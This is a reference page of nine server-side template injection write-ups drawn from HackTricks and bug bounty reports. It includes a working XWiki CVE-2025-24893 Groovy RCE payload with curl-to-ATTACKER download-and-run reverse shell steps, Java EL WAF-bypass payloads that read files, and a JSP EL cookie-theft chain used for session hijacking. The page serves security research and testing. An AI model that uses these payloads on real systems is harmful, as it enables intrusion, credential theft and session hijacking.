# SSTI — Techniques

9 step-by-step write-ups.

## Discovery / Fingerprinting

**Target:** N/A (reference: HACKTRICKS)

Before trying framework-specific payloads, confirm that your reflection lands inside a part of the DOM that is actually processed by the framework:

- **AngularJS**: look for `ng-app`, `ng-controller`, `ng-bind`, `ng-bind-html`, or a global `window.angular`
- **Vue**: look for `v-` directives, Vue-controlled DOM roots, or Vue globals/devtools markers
- **Alpine.js**: look for `x-data`, `x-html`, `x-on`, etc. Even if the target is not directly exploitable via ``, these markers tell you that client-side expression evaluation exists nearby

Quick workflow:

1. Confirm reflection with a unique marker
2. Probe with a simple expression such as ``
3. If the expression is evaluated, switch to framework-specific RCE/XSS payloads
4. If `` is not evaluated, look for **directive/event sinks** (`ng-focus`, `v-html`, inline bindings, alternate delimiters, or dynamic template compilation)

OWASP's current WSTG recommends identifying the framework first and then checking whether your reflection is re-parsed as a template rather than only inserted as inert text/HTML.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Vue 2 compiler as a prototype-pollution gadget

**Target:** N/A (reference: HACKTRICKS)

CSTI can also be the second stage of a **client-side prototype pollution** chain. The Vue 2 template compiler used inherited values of properties such as `staticClass` and `staticStyle` while generating render code. If another bug lets an attacker set these properties on `Object.prototype`, later template compilation can turn the polluted string into JavaScript execution. The 2024 advisory covers `vue-template-compiler` versions from 2.0.0 up to, but not including, 3.0.0. Vue 2 has no upstream patched release for this issue.

Treat this as a chain, not as a standalone `` injection:

1. Confirm a controllable client-side prototype-pollution source.
2. Check whether the full Vue build, `Vue.compile`, or another runtime template compiler is present.
3. Trigger compilation only after the polluted property is set.
4. Remove the polluted property between tests. Otherwise, unrelated components may break and create misleading results.

A runtime-only build removes this particular compilation sink. It does not fix the original prototype-pollution source.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## XWiki SolrSearch Groovy RCE (CVE-2025-24893)

**Target:** N/A (reference: HACKTRICKS)

XWiki ≤ 15.10.10 (fixed in 15.10.11 / 16.4.1 / 16.5.0RC1) renders unauthenticated RSS search feeds through the `Main.SolrSearch` macro. The handler takes the `text` query parameter, wraps it in wiki syntax and evaluates macros, so injecting `}}}` followed by `` executes arbitrary Groovy in the JVM.

1. **Fingerprint & scope** – When XWiki is reverse-proxied behind host-based routing, fuzz the `Host` header (`ffuf -u http://<ip> -H "Host: FUZZ.target" ...`) to discover the wiki vhost, then browse `/xwiki/bin/view/Main/` and read the footer (`XWiki Debian 15.10.8`) to pin the vulnerable build.
2. **Trigger SSTI** – Request `/xwiki/bin/view/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7Dprintln(%22Hello%22)%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D%20`. The RSS item `<title>` will contain the Groovy output. Always “URL-encode all characters” so spaces stay as `%20`; replacing them with `+` makes XWiki throw HTTP 500.
3. **Run OS commands** – Swap the Groovy body for `println("id".execute().text)`. `String.execute()` spawns the command directly with `execve()`, so shell metacharacters (`|`, `>`, `&`) are not interpreted. Use a download-and-execute pattern instead:
   - `"curl http://ATTACKER/rev -o /dev/shm/rev".execute().text`
   - `"bash /dev/shm/rev".execute().text` (the script holds the reverse shell logic).
4. **Post exploitation** – XWiki stores database credentials in `/etc/xwiki/hibernate.cfg.xml`; leaking `hibernate.connection.password` gives real-system passwords that can be reused over SSH. If the service unit sets `NoNewPrivileges=true`, tools such as `/bin/su` will not gain additional privileges even with valid passwords, so pivot via SSH instead of relying on local SUID binaries.

The same payload works on `/xwiki/bin/get/Main/SolrSearch`, and the Groovy stdout is always embedded in the RSS title, so it is easy to script enumeration of commands.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Ssti

**Target:** N/A (reference: NOTES)

1. http://site.com/p?kod={5*5}  
2. got server error > analyze > disclosed info

-- try  in signup fields and url parameters and notice when sending reset pass emails, etc.
${7*7}
<%= 7*7 %>

 ${7*7} <%= 7*7 %>
Root cause: N/A (reference technique, no target context)

---

## SSTI — Template Injection

**Target:** N/A (reference: personal security KB)

1. Inject probes in input fields, URL params, profile fields, email reset fields
2. Confirm SSTI with {{5*5}} — if 25 returned, vulnerable
3. Use polyglot to detect engine: ${{<%[%'"}}%\
4. Identify engine from error messages or response behavior
5. Use engine-specific payload for RCE or data exfil
6. Try in email fields — may trigger SSTI when sending reset emails

Root cause: N/A (reference technique, no target context)

---

## Escalating a curly-brace SSTI (P4) to stored XSS

**Target:** Bug bounty target (redacted)

**Severity/Bounty:** P4 escalated

1. The first name, last name and address fields accept `{{ }}` with no filtering.
2. `{{7*7}}` evaluates, confirming server-side template injection (P4 on its own).
3. URL-encode and inject via Burp: `{{ <svg/onload=prompt("XSS")> }}` - the template engine renders the markup.
4. The payload is self-XSS until you find the section where the same fields are displayed to other users, making it stored XSS.
Root cause: User input is rendered by a template engine that evaluates expressions, and the same field is later output to other users without encoding.

> Source: https://sagarsajeev.medium.com/escalating-ssti-to-reflected-xss-using-curly-braces-825685bd93ec

---

## Java EL injection in an Asian payment provider: from ${7*7} to file read past Cloudflare

**Target:** Leading Asian payment system (redacted)

**Severity/Bounty:** Severity raised to high after escalation

1. A request parameter reflects its value with a twist - send `${7*7}` and the response contains `49`, confirming server-side expression evaluation (Java EL).
2. Spray the PayloadsAllTheThings/HackTricks SSTI lists; only a few work, so identify the language: Java, and the engine is reachable through `ScriptEngineManager`.
3. Probe the engine without tripping the WAF:
   `${'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineFactories()[0].getLanguageName()}`
4. Cloudflare blocks `eval(` and `exec(` but not `evaluate`/`execute` - bypass the keyword by encoding the parenthesis as `\u0028` in the GBK trick: `eval\u0028'...'`.
5. Read files with Nashorn: `${'b'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('nashorn').eval\u0028'java.lang.System.getProperty("user.home")'}` and then Java file-reading classes for `/etc/passwd`.
6. The WAF also blocks `runtime`, `whoami`, `etc/passwd` - split them as `'Run'+'time'` / `"who"+"ami"` string concatenation and keep going.
7. A shell was obtained (`UnixProcess` instance) but no reverse shell landed; report the confirmed expression evaluation plus arbitrary file read.
Root cause: The parameter is interpolated into a Java Expression Language template, and the WAF's keyword blacklist is bypassable with GBK-encoded parentheses and string-concatenated class/method names.

> Source: https://medium.com/@jazdprince/doing-it-the-researchers-way-how-i-managed-to-get-ssti-server-side-template-injection-which-66b239ca0104

---

## JSP EL injection in the username field printed HttpOnly cookies, and an XSS turned it into session hijack ($2,500)

**Target:** Video platform (redacted)

**Severity/Bounty:** $2,500

1. Walking the app with Logger++ on, note a redirect parameter shaped like `?redirect=${redirectURL}` - an unrendered template expression and a strong hint the backend evaluates EL somewhere.
2. Test the profile "change name" request with `${2*2}`: the response renders `John4`, confirming JSP Expression Language evaluation of stored input.
3. Enumerate EL objects and functions. `${header.cookie}` in the name field returns the cookie header of the request that renders the profile - including HttpOnly cookies the browser never exposes to JavaScript.
4. To weaponise it cross-user, find an XSS on the same origin that can change the victim's name to `${header.cookie}`; here an XSS in a video page did it.
5. Chain: the XSS sets the victim's name to the EL payload, triggers a profile render and forwards the response, cookies included, to the attacker - session hijack.
6. Report the two-part chain, noting the SSTI alone already leaks request secrets and the XSS is what makes it cross-user.
Root cause: The username was rendered through the JSP Expression Language, so stored `${...}` expressions executed server-side and could print request headers, and an XSS let an attacker plant the expression in another user's name.

> Source: https://therceman.medium.com/bug-bounty-writeup-2500-reward-for-session-hijack-via-chained-attack-2a4462e01d4d

---

## A signup form evaluated `{{7*7}}` and printed the result back in the confirmation e-mail

**Target:** Insurance group (Achmea) subdomains

**Severity/Bounty:** Medium (T-shirt, Hall of Fame and a EUR 50 reward)

1. On a signup form, fill every field with a template expression instead of a name: `{{7*7}}`.
2. Submit it. The confirmation e-mail that comes back contains the evaluated value - `49` - instead of the literal text: the template engine ran server-side on the submitted fields.
3. The HTML injection check (`<i>`, `<b>`) had produced nothing, because the e-mail escaped the markup - but the template expression was still evaluated, so use expression syntax to fingerprint the engine before deciding the class of the bug.
4. Do not stop at the first form: the developer wrote the same handler for several signup pages, and a second subdomain had an identical vulnerable form - that second report is what brought the Hall of Fame and the reward.
5. Report the template evaluation with the harmless proof (`{{7*7}}` -> 49) and ask which engine it is, so the team can fix the escaping rather than just the field.
6. Rule of thumb for triage: an output that changes when you change the input is not escaping, it is evaluation - arithmetic, `{{7*7}}` and `{%...%}` are the cheapest fingerprints there is.
Root cause: The signup handler passed user input into a server-side template that was rendered into the confirmation e-mail, so template expressions in the submitted fields were evaluated.

> Source: https://medium.com/@bug.hun3r/ssti-got-me-t-shirt-50-a8672ca766c9
